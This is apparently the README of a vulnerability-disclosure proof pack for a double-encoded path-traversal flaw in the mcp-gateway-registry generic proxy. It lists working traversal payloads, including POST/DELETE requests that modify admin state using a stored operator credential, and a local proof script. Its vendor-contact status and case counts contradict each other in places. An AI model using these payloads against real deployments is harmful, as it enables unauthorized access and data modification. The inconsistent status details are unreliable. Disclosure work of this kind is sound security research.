# mcp-gateway-registry-cve — MCPGW-GP-01 proof pack

CVE submission pack for a confirmed generic-proxy path-escape vulnerability in
[agentic-community/mcp-gateway-registry](https://github.com/agentic-community/mcp-gateway-registry).

Verified against repository HEAD `426369ac0e3ac118181a105ae951700a4f590005`
(`1.40.0-10-g426369ac`, 2026-12-14). The v0.3.2 proof runs locally with real nginx,
the real guard/URL/header helpers, the **real registry credential-vending
endpoint**, and a stateful backend that proves actual state mutation — all
extracted from HEAD. No remote deployment was tested and no vendor report was
sent.

Public repository: <https://github.com/Teycir/mcp-gateway-registry-cve>.

## Index

| Item | Entry point |
|---|---|
| Finding | `MCPGW-GP-01` — generic-proxy encoded path traversal with stored upstream credentials |
| Draft advisory | [`cve-submission/advisory.md`](cve-submission/advisory.md) |
| One-command proof | [`pocs/run_local_proof.sh`](pocs/run_local_proof.sh) |
| Timeline | [Timeline](#timeline) |
| Evidence | [`evidence/`](evidence/) · [`evidence/proof-output.txt`](evidence/proof-output.txt) |
| Disclosure status | [Disclosure status](#disclosure-status) · [`disclosure/contact-log.md`](disclosure/contact-log.md) |

## Contents

- [Index](#index)
- [Contents](#contents)
- [Timeline](#timeline)
- [Vulnerabilities found](#vulnerabilities-found)
- [The bug, simply](#the-bug-simply)
- [Attack path](#attack-path)
- [Potential harm](#potential-harm)
- [Affected](#affected)
- [Severity](#severity)
- [What is proven](#what-is-proven)
- [Repo layout](#repo-layout)
- [Reproduce](#reproduce)
- [Report metadata](#report-metadata)
- [Disclosure status](#disclosure-status)
- [Evidence](#evidence)
- [License](#license)

## Timeline

| UTC | Event | Proof |
|---|---|---|
| 2026-12-14T15:46:40-05:00 | Audited target HEAD `426369ac0e3ac118181a105ae951700a4f590005` (`1.40.0-10-g426369ac`) | `evidence/source_snippets.txt` |
| 2026-12-14T22:09Z–22:10Z | First local end-to-end proof with nginx 1.24.0, uvicorn and the extracted repository helpers | `evidence/proof-output.txt` |
| 2026-12-14T22:21Z | Clean reproducible proof rerun from `pocs/run_local_proof.sh` | `evidence/proof-output.txt`, `evidence/hop-records.jsonl` |
| 2026-12-14T23:05:51Z | Private GitHub repository `Teycir/mcp-gateway-registry-cve` created with description and topics; proof pack pushed to the private remote | <https://github.com/Teycir/mcp-gateway-registry-cve> |
| 2026-12-15T00:25Z | v0.2 proof: real `vend_generic_upstream_headers` endpoint exercised end-to-end; protected `/admin` impact and POST/DELETE write cases added | `evidence/proof-output.txt`, `evidence/vend-stdout.log`, `cve-submission/report_20261215_v02.md` |
| 2026-12-15T00:33Z | v0.3 proof: stateful backend proves actual state mutation (PWN-001 added/removed, verified by re-reads); second backend implementation (`BACKEND_IMPL=python`) reproduces the primary traversal (secondary malformed-path cases differ per backend); unit-level guard check added | `evidence/proof-output.txt`, `evidence/proof-output-python-backend.txt`, `evidence/guard-check.txt`, `cve-submission/report_20261215_v03.md`, `cve-submission/REPRODUCE.md` |
| 2026-12-15T00:41Z | v0.3.1: reproducibility fixes (explicit backend workdir), case counts corrected (19 gateway cases / 17 reach backend / 1 direct control), credential-privilege ladder added (admin vs read-only vs no stored credential) | `evidence/proof-output.txt`, `evidence/proof-output-python-backend.txt`, `cve-submission/report_20261215_v031.md` |
| 2026-12-15 | VulnCheck submission created — tracking ID `28963997-751a-478c-941f-d79aaebabd54` | VulnCheck platform |
| 2026-12-15T00:55Z | Repository made public on GitHub with description, topics and tag `v0.3.2` (frozen disclosure candidate) | <https://github.com/Teycir/mcp-gateway-registry-cve> |
| 2026-12-15T00:50Z | v0.3.2: advisory wording corrections — "identical" backend claim narrowed (multi-traversal diverges: nginx 400 vs python /admin), local paths scrubbed from public docs; technical proof frozen | `cve-submission/advisory.md`, `cve-submission/report_20261215_v031.md` |

Vendor disclosure email sent on 2026-12-15 to `aws-security@amazon.com`
with copies to maintainers `aroraai@amazon.com` and `db2winfb@gmail.com`;
awaiting response. No CVE request or CNA submission has been filed.

## Vulnerabilities found

| ID | Vulnerability | Severity | CVSS 3.1 | Status |
|---|---|---|---|---|
| MCPGW-GP-01 | Generic-proxy encoded path traversal reaches sibling paths on the target host with stored upstream credentials | High (configuration-dependent; feature off by default) | 8.2 provisional `CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:C/C:H/I:H/A:N` | Confirmed locally; no vendor contact; no CVE |
| — | OBS-01: generic-proxy INFO log writes request-derived `entity_path` without escaping (`auth_server/server.py:11734`) | Informational | — | Hardening note; not claimed as a verified finding |

Details and PoCs: [`cve-submission/advisory.md`](cve-submission/advisory.md) ·
[`cve-submission/report_20261214_221605.md`](cve-submission/report_20261214_221605.md) ·
[`disclosure/contact-log.md`](disclosure/contact-log.md)

## The bug, simply

The generic proxy lets the gateway call an external REST backend with stored
operator credentials. The registered target URL includes a base path, for
example `https://backend.example/v1`. The gateway must keep the request inside
that base path.

The path checks reject only a literal `..` segment after ASGI decoding. They do
not reject encoded dots or encoded separators, and the host check does not check
the path. A double-encoded `..` (`%252e%252e`) survives as `%2e%2e` in
`entity_path`, passes both checks, and becomes part of the outbound URL. A
backend that decodes and normalizes dot segments resolves the escaped path to
a sibling endpoint, such as `/admin`, while the stored operator credential is
still attached.

## Attack path

```text
client: GET /gateway/skill/proxy-demo/%252e%252e/admin
  -> nginx generic location (proxy_pass /proxy/skill/skills/proxy-demo/)
  -> ASGI entity_path = "skills/proxy-demo/%2e%2e/admin"
  -> verify_generic_proxy_token: literal ".." split check passes
  -> _build_generic_outbound_url: literal ".."/scheme/@ checks pass
  -> _assert_outbound_host_pinned: scheme/host/port equal, path not checked
  -> vend: REAL vend_generic_upstream_headers re-verifies token, resolves entity,
     cross-checks registered URL, Fernet-decrypts stored X-API-Key
  -> outbound: https://backend/v1/%2e%2e/admin?fixed=operator
  -> backend normalizes path -> /admin (403 without credential) with X-API-Key
```

## Potential harm

- **Credential and authorization boundary bypass:** an authorized caller can
  use the operator's stored upstream credential — vended by the real registry
  credential path — against sibling paths on the same host, including another
  tenant path or an internal admin path.
- **Read and integrity impact demonstrated locally:** the v0.3.2 proof retrieves
  synthetic admin records from credential-gated `/admin` and proves actual
  state mutation — a POST through the escaped path persists item `PWN-001`
  (verified by re-read) and a DELETE removes it (verified absent). Reproduced
  on two independent backend implementations (nginx 1.24.0 normalization and a
  Python `http.server` backend with its own decode+normalize over TLS).
  Generic-proxy tokens are method-bound, but a caller can request a token for
  any method the entity allows. Impact on a real backend depends on its
  routes and state.
- **Impact scales with the stored credential's privilege:** the same traversal
  against three entities carrying an admin key, a read-only key, and no stored
  credential produced 200-with-data, 403-on-write, and 403 respectively —
  confirming the escape inherits whatever authority the operator configured,
  not a fixed privilege level.
- **No cross-host SSRF demonstrated:** the host-pin check still keeps scheme,
  host and port on the pinned target. The bypass is path confinement within
  one origin.
- **Exposure conditions:** `gateway_generic_proxy_enabled` is `false` by
  default. Exploitation also needs an authorized caller for a proxied entity
  with stored upstream headers, a path-scoped target URL, and a backend that
  normalizes decoded dot segments (for example nginx, Go HTTP handlers, or
  many API gateways).

## Affected

- `agentic-community/mcp-gateway-registry` HEAD
  `426369ac0e3ac118181a105ae951700a4f590005` (`1.40.0-10-g426369ac`, 2026-12-14)
- Vulnerable code: `auth_server/internal_request_token.py:630`,
  `auth_server/server.py:11231-11318`, `auth_server/server.py:11718-11740`
- Other versions with the same generic-proxy guard code may be affected; not
  systematically verified
- The generic-proxy feature is disabled by default
  (`registry/core/config.py:1679`, `docs/design/gateway-generic-proxy.md:418`)

## Severity

- **High when exploited conditions exist; Moderate by default** because the
  generic proxy is off by default.
- **CVSS 3.1: 8.2 provisional** —
  `CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:C/C:H/I:H/A:N`
- Conservative read-only alternative: **7.1** with `I:L`
  (`CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:C/C:H/I:L/A:N`).
- The score assumes a path-normalizing backend and sensitive sibling
  endpoints. The v0.3.2 proof exercised GET `/admin` (protected synthetic
  records) plus a verified state mutation (POST added `PWN-001`, DELETE
  removed it, both confirmed by independent re-reads) against the synthetic
  credential-gated backend — on two independent backend implementations —
  with the real vend path. It did not test a real third-party backend or
  tenant isolation. Ratings are the reporter's own and are not
  vendor-confirmed.

## What is proven

Tested locally against HEAD (`426369ac0e3ac118181a105ae951700a4f590005`), v0.3.2:

1. **Front nginx** on `127.0.0.1:18080` uses the same location and
   `proxy_pass` URI shape as `NginxConfigService._create_generic_proxy_block()`.
2. **Vend service** on `127.0.0.1:18083` runs the real
   `vend_generic_upstream_headers` from `registry/api/egress_auth_routes.py`:
   generic-proxy token re-verification, repository lookup, registered-URL
   cross-check and Fernet decrypt of the stored header. Only the MongoDB
   repository is replaced by an in-memory entity fixture.
3. **Auth-hop app** on `127.0.0.1:18081` runs the real functions extracted
   from HEAD: `verify_generic_proxy_token`, `_norm_path`,
   `_build_generic_outbound_url`, `_assert_outbound_host_pinned`,
   `_vend_generic_upstream_headers`, and the generic header
   strip/merge/assert helpers. Generic-proxy tokens are minted by the real
   `internal_request_token.py` code (`mint_tokens.py`).
4. **Backend** on `127.0.0.1:18082` — two implementations, same result:
   - `BACKEND_IMPL=nginx` (default): TLS nginx normalizes the request URI and
     proxies to `backend_app.py` on `:18084`.
   - `BACKEND_IMPL=python`: `backend_app.py` terminates TLS itself on `:18082`
     and performs its own percent-decode + dot-segment normalization.
   The app gates `/admin*` behind the operator `X-API-Key` (403 without it),
   serves synthetic admin records on GET, and mutates real in-process state on
   POST/DELETE `/admin/items`.
5. A synthetic entity is bound to `skills/proxy-demo` with target
   `https://127.0.0.1:18082/v1?fixed=operator` and a stored non-overridable
   header `X-API-Key: OPERATOR-API-KEY-7f3d-synthetic`, encrypted at rest via
   the real `credential_encryption` codec.

Verified cases (17 total):

| Case | Client path | Result |
|---|---|---|
| Baseline | `/gateway/skill/proxy-demo/reports` | `200`, backend `uri=/v1/reports`, real `X-API-Key` attached |
| Baseline + query | `.../reports?probe=caller-item` | `200`, caller query preserved |
| Literal `..` | `/gateway/skill/proxy-demo/../admin` | `404` at front nginx |
| Single encoded | `/gateway/skill/proxy-demo/%2e%2e/admin` | `404` at front nginx |
| Double encoded | `/gateway/skill/proxy-demo/%252e%252e/admin` | **`200` `/admin` + synthetic admin records + real `X-API-Key`** |
| Mixed-case double | `/gateway/skill/proxy-demo/%252E%252E/admin` | **`200` `/admin` + synthetic admin records** |
| Triple encoded | `/gateway/skill/proxy-demo/%25252e%25252e/admin` | `200`, backend `uri=/v1/%2e%2e/admin` (no escape) |
| Encoded slash | `.../%252e%252e%252fadmin` | **`200` `/admin` + synthetic admin records** |
| Backslash | `.../%252e%252e%255cadmin` | `200`, backend `uri=/v1/..\admin` (not a separator for nginx) |
| Multi-traversal | `.../%252e%252e%252f%252e%252e%252fadmin` | `400` at backend nginx |
| POST traversal | `POST .../%252e%252e/admin/items` `{"id":"PWN-001"}` | **`200` `state_changed`; `PWN-001` persisted** |
| State re-read | `GET .../%252e%252e/admin/items` | **`200`, items now include `PWN-001`** |
| DELETE traversal | `DELETE .../%252e%252e/admin/items/PWN-001` | **`200` `state_changed`; item removed** |
| State re-read | `GET .../%252e%252e/admin/items` | **`200`, `PWN-001` absent again** |
| Control | direct `GET /admin` on backend, no credential | `403` |

The vend service logged the real vend for every forwarded request:

```text
generic upstream-headers vended for skill/skills/proxy-demo: defaults=['X-API-Key'] overridable=[]
```

The auth hop recorded for the double-encoded exploit:

```json
{
  "raw_path": "/proxy/skill/skills/proxy-demo/%252e%252e/admin",
  "entity_path": "skills/proxy-demo/%2e%2e/admin",
  "bound_path": "skills/proxy-demo",
  "outbound_url": "https://127.0.0.1:18082/v1/%2e%2e/admin?fixed=operator",
  "vended_headers": {"X-API-Key": "OPERATOR-API-KEY-7f3d-synthetic"},
  "forwarded_headers": {"x-api-key": "OPERATOR-API-KEY-7f3d-synthetic"},
  "backend_status": 200,
  "backend_body": "{\"synthetic_admin_records\":[...],\"uri\":\"/admin\"}"
}
```

Simulated parts of the harness: the MongoDB repository is an in-memory entity
fixture, `registry.auth.internal_replay_store.consume_jti` is an in-memory
accept-once set (same semantics as the DocumentDB implementation), and the
backend application is a synthetic stateful service (the target product is the
gateway, not the upstream). JWT mint/verify, the SSRF `url_guard`, Fernet
encrypt/decrypt, the vend endpoint, the path guards, the host check, the
header merge, nginx normalization and the httpx request-target behavior are
all real. `pocs/check_path_guards.py` exercises the extracted URL builder
directly as a unit-level regression check (see `evidence/guard-check.txt`).

## Repo layout

| Path | Contents |
|---|---|
| `advisory.json` | Machine-readable facts for agents and triage tools |
| `AGENTS.md` | Agent entry point and repository rules |
| `PRIORITY.md` | Authorship and disclosure record (no public timestamp yet) |
| `README.md` | Overview, findings, proof summary, reproduce steps |
| `cve-submission/` | Draft advisory, report, manifest and PoC copies |
| `disclosure/` | Contact log and empty draft/sent/received trees (nothing sent) |
| `evidence/` | Captured proof output, logs, configs, generated harness and code excerpts |
| `pocs/` | Portable local proof scripts and nginx harness builder |
| `priority-anchors/` | Placeholder; no public snapshot exists yet |
| `submission/` | Placeholder; no CNA/VulnCheck/VulDB submission filed yet |

## Reproduce

### One command

```bash
cd <submission-repo-root>
./pocs/run_local_proof.sh
```

The script prepares everything it needs:

1. Uses the sibling checkout at `../mcp-gateway-registry`, or clones
   `agentic-community/mcp-gateway-registry` at the tested commit
   `426369ac0e3ac118181a105ae951700a4f590005` into `$WORKDIR/target-repo` if
   that checkout is missing.
2. Uses the current Python if it already has FastAPI, uvicorn, httpx, pydantic,
   pydantic-settings, PyJWT and cryptography. If not, it creates a local virtual
   environment in `$WORKDIR/venv` and installs `pocs/requirements.txt` with `uv`
   or `pip`. It does not modify the system Python.
3. Uses system nginx, a cached local copy, or downloads the Ubuntu nginx package
   with `apt-get download nginx` and extracts it into `$WORKDIR/nginxroot` with
   `dpkg-deb -x`. It needs no root access.
4. Generates a self-signed TLS certificate for the backend (the real vend code
   only returns credential headers for HTTPS targets) and checks that loopback
   ports are free.
5. Mints real generic-proxy tokens, builds the harness from the real target
   helper functions (auth hop + vend service + stateful backend app + nginx
   configs), starts all services, sends 19 raw requests across GET/POST/DELETE
   including a read→write→read→delete→read state sequence, stops all processes,
   and checks the expected result automatically.

Expected final lines:

```text
[+] PROOF OK: 17 request(s) reached the backend; escaped requests carried the REAL vended operator credential OPERATOR-API-KEY-7f3d-synthetic.
[+] Control: direct /admin without credential -> HTTP 403.
[+] Output saved in /tmp/mcp-gateway-registry-proof
```

The script exits non-zero if a required check fails. Full output is printed and
saved to `$WORKDIR/proof-output.txt` together with logs and hop records.

### Options

```bash
REPO_DIR=/path/to/mcp-gateway-registry \
WORKDIR=/tmp/mcp-gateway-registry-proof \
FRONT_PORT=28080 HOP_PORT=28081 BACKEND_PORT=28082 APP_PORT=28084 VEND_PORT=28083 \
BACKEND_IMPL=nginx NGINX_BIN=/path/to/nginx \
./pocs/run_local_proof.sh
```

- `REPO_DIR` — target checkout (default: sibling `../mcp-gateway-registry`)
- `WORKDIR` — scratch/output directory (default: `/tmp/mcp-gateway-registry-proof`)
- `FRONT_PORT`, `HOP_PORT`, `BACKEND_PORT`, `APP_PORT`, `VEND_PORT` — loopback ports; must be different
- `BACKEND_IMPL` — `nginx` (default: TLS nginx normalizes → stateful app) or `python` (stateful app terminates TLS and normalizes itself; second backend implementation)
- `NGINX_BIN` — nginx binary; if empty the script finds or downloads nginx
- `FORCE_LOCAL_VENV=1` — force the local Python environment path
- `AUTO_CLONE=0` — fail instead of cloning if the target checkout is missing

The script binds only `127.0.0.1` and does not contact a remote deployment.
Expected exploit excerpt:

```text
CASE double-encoded: GET /gateway/skill/proxy-demo/%252e%252e/admin
HTTP/1.1 200 OK
...
{"synthetic_admin_records":[{"id":"USR-0001","role":"admin",...}],"uri":"/admin"}
```

Unit-level guard check (no traffic):

```bash
REPO_DIR=/path/to/mcp-gateway-registry ./pocs/check_path_guards.py
```

## Report metadata

| Field | Value |
|---|---|
| Target | `agentic-community/mcp-gateway-registry` |
| Tested commit | `426369ac0e3ac118181a105ae951700a4f590005` (`1.40.0-10-g426369ac`) |
| Commit date | 2026-12-14 15:46:40 -0500 |
| Feature flag | `gateway_generic_proxy_enabled` (default `false`) |
| Proof environment | Ubuntu 24.04.5 LTS, Python 3.12.3, nginx 1.24.0 (Ubuntu), local loopback only |
| Scope | Source review + local end-to-end proof; no remote deployment tested |
| Status | Confirmed locally; frozen at v0.3.2; disclosure email sent 2026-12-15, awaiting vendor response |
| Finding ID | `MCPGW-GP-01` |
| CVE | none assigned or requested |

## Disclosure status

The target repository's `SECURITY.md` directs reports to
`aws-security@amazon.com`. The disclosure email was sent on 2026-12-15;
awaiting vendor response. This repository is public on GitHub at
<https://github.com/Teycir/mcp-gateway-registry-cve>.
No CVE, GHSA, CNA case or vendor acknowledgement exists.
See [`disclosure/contact-log.md`](disclosure/contact-log.md).

## Evidence

- `evidence/proof-output.txt` — raw HTTP responses for all 19 cases plus fixture, records and logs (nginx backend)
- `evidence/proof-output-python-backend.txt` — same proof against the second backend implementation
- `evidence/guard-check.txt` — unit-level path-guard escape table
- `evidence/hop-records.jsonl` — one JSON record per request that reached the auth hop
- `evidence/backend-access.log`, `evidence/backend-app.log` — backend logs (normalized uri, raw target, vended `X-API-Key`, app state log)
- `evidence/front-access.log` — front nginx access log
- `evidence/vend-stdout.log`, `evidence/hop-stdout.log` — real vend and auth-hop logs
- `evidence/front.conf`, `evidence/backend.conf` — generated nginx configs for the captured run
- `evidence/hop_app.py`, `evidence/vend_app.py`, `evidence/backend_app.py`, `evidence/mint_tokens.py`, `evidence/proof_boot.py` — generated apps/fixtures (repo code extracted from HEAD + synthetic stateful backend)
- `evidence/tokens.json` — real minted generic-proxy tokens used in the captured run
- `evidence/source_snippets.txt` — vulnerable code excerpts with line numbers (incl. vend endpoint)
- `evidence/environment.txt`, `evidence/nginx-version.txt` — environment record
- `evidence/SHA256SUMS.txt` — integrity manifest for `evidence/` (run `sha256sum -c evidence/SHA256SUMS.txt` from the repo root)

## License

[MIT License](LICENSE) — Copyright (c) 2026 Teycir
